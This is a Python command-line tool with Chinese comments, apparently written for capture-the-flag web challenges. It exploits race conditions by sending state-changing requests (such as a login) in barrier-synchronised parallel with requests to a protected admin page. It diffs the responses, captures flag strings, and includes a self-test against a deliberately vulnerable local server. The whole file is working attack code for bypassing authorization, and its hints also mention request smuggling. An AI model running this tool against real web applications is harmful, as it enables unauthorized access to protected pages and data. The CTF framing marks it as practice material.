#!/usr/bin/env python3
"""race —— 竞态窗口压测器(屏障同步 + 响应差分 + 命中即停)。

定位:一类"权限检查读的是全局状态"的题,必须让**状态设置请求**与
**权限检查请求**在同一时间窗口内并发才有机会命中。人工写法常见三个缺项:
  ① 没有屏障同步,线程其实被串行化了;
  ② 只看自己的响应,不看"与基线的差分"(命中页往往只是少了 denial 文案);
  ③ 命中一次就被后续请求覆盖,没保存证据。
本工具补齐三点:每轮 Barrier 对齐、target 响应与基线逐轮 diff、
任何差异立即打印并保存(命中 --expect 则停)。

用法:
  race.py run --trigger 'http://h/login' --trigger-data 'username=test&password=test' \\
      --target 'http://h/admin_panel' --rounds 200 --threads 16
  race.py run --trigger 'http://h/wifi_settings' --trigger-data 'x=1' \\
      --target 'http://h/admin_panel' --cookie 'session=abc' --expect 'flag\\{'

退出码:0=命中(或出现差异);1=全轮无差异;2=连通失败。
"""
import argparse
import hashlib
import re
import sys
import threading
import urllib.error
import urllib.request

UA = "Mozilla/5.0 (race)"


def fetch(url, data=None, cookie="", timeout=8):
    h = {"User-Agent": UA}
    if cookie:
        h["Cookie"] = cookie
    if data is not None:
        h["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        r = urllib.request.urlopen(urllib.request.Request(url, data=data, headers=h),
                                   timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception:  # noqa: BLE001
        return -1, b""


def sig(st, b):
    return (st, len(b), hashlib.sha1(b[:4096]).hexdigest()[:10])


def brief(b, n=90):
    return " ".join(b.decode("utf-8", "replace").split())[:n]


def cmd_run(cfg):
    b_st, b_body = fetch(cfg.target, None, cfg.cookie, cfg.timeout)
    if b_st < 0:
        print("[-] target 不可达", file=sys.stderr)
        return 2
    baseline = sig(b_st, b_body)
    print(f"== target 基线 {baseline}  {brief(b_body, 70)}")
    print(f"== trigger {cfg.trigger}  data={cfg.trigger_data!r}")
    print(f"== rounds={cfg.rounds} threads={cfg.threads} 屏障同步\n")
    stop = threading.Event()
    hits = []
    lock = threading.Lock()

    def worker(rnd, idx, barrier):
        barrier.wait()
        if stop.is_set():
            return
        if idx % 2 == 0:
            # 触发状态变更
            fetch(cfg.trigger, cfg.trigger_data.encode(), cfg.cookie, cfg.timeout)
        else:
            st, b = fetch(cfg.target, None, cfg.cookie, cfg.timeout)
            s = sig(st, b)
            if s != baseline:
                txt = b.decode("utf-8", "replace")
                fl = re.findall(r"flag\{[^}]*\}", txt)
                with lock:
                    hits.append((rnd, idx, st, len(b), fl[0] if fl else "", brief(b, 120)))
                    print(f"[+] round={rnd} thread={idx} HTTP {st} len={len(b)} "
                          f"{brief(b, 90)}" + (f"  FLAG={fl[0]}" if fl else ""))
                    if cfg.expect and re.search(cfg.expect, txt):
                        stop.set()

    for rnd in range(1, cfg.rounds + 1):
        if stop.is_set():
            break
        barrier = threading.Barrier(cfg.threads)
        ts = [threading.Thread(target=worker, args=(rnd, i, barrier))
              for i in range(cfg.threads)]
        for t in ts:
            t.start()
        for t in ts:
            t.join()
        if rnd % 20 == 0:
            print(f"    ... round {rnd}/{cfg.rounds}, 差异 {len(hits)} 次", flush=True)
    print()
    if hits:
        print(f"[+] 共 {len(hits)} 次与基线不同;首条: round={hits[0][0]} "
              f"HTTP {hits[0][2]}  FLAG={hits[0][4] or '-'}")
        print("    处置:① 把命中那一轮的请求顺序/线程配置固定下来复跑;")
        print("          ② 若命中页含 denial 之外的内容,直接抓 flag;")
        print("          ③ 竞态命中率低时加大 rounds 或把 trigger 换成更慢的端点(写库/发信)。")
        return 0
    print("[-] 全轮无差异。排查:")
    print("    1) trigger 是否真的改全局状态(先单发看它自己的响应/副作用);")
    print("    2) 是否要求同 session(--cookie 传你自己的会话);")
    print("    3) 窗口太短:用更耗时的 trigger(上传/发邮件/大查询)或加 --threads;")
    print("    4) 检查是否是 CL.TE/TE.CL 走私而非竞态(见 playbooks/web.md 走私节)。")
    return 1


def selftest():
    import time
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    state = {"busy": False}

    class H(BaseHTTPRequestHandler):
        def _p(self, body, code=200):
            b = body.encode()
            self.send_response(code)
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)

        def do_POST(self):
            n = int(self.headers.get("Content-Length") or 0)
            self.rfile.read(n)
            if self.path.startswith("/login"):
                state["busy"] = True
                time.sleep(0.12)   # 模拟慢登录(窗口)
                state["busy"] = False
                self._p("ok")
            else:
                self._p("no", 404)

        def do_GET(self):
            if self.path.startswith("/admin_panel"):
                if state["busy"]:
                    self._p("ADMIN PANEL flag{selftest-race}")
                else:
                    self._p("Only administrator users can open this section", 403)
            else:
                self._p("home")

        def log_message(self, *a):
            pass

    srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    cfg = argparse.Namespace(
        trigger=f"http://127.0.0.1:{port}/login", trigger_data="username=test&password=test",
        target=f"http://127.0.0.1:{port}/admin_panel", rounds=40, threads=12,
        cookie="", expect=r"flag\{", timeout=5)
    print("== run")
    rc = cmd_run(cfg)
    srv.shutdown()
    ok = rc == 0
    print(f"\n[{'PASS' if ok else 'FAIL'}] 慢登录窗口内并发读 admin_panel → 应捕获 flag")
    print(f"selftest {'OK' if ok else 'FAILED'} (1/1)")
    return 0 if ok else 1


def main():
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="竞态窗口压测(屏障同步+差分+命中即停)")
    sub = ap.add_subparsers(dest="cmd")
    p = sub.add_parser("run")
    p.add_argument("--trigger", required=True, help="设置状态/变慢的请求 URL")
    p.add_argument("--trigger-data", default="", help="trigger 的 POST body")
    p.add_argument("--target", required=True, help="要越权读取的 URL")
    p.add_argument("--rounds", type=int, default=200)
    p.add_argument("--threads", type=int, default=16)
    p.add_argument("--cookie", default="")
    p.add_argument("--expect", default=None, help="命中即停的正则(如 flag\\{)")
    p.add_argument("--timeout", type=float, default=8)
    a = ap.parse_args()
    if a.cmd != "run":
        ap.print_help()
        return 2
    return cmd_run(a)


if __name__ == "__main__":
    sys.exit(main())
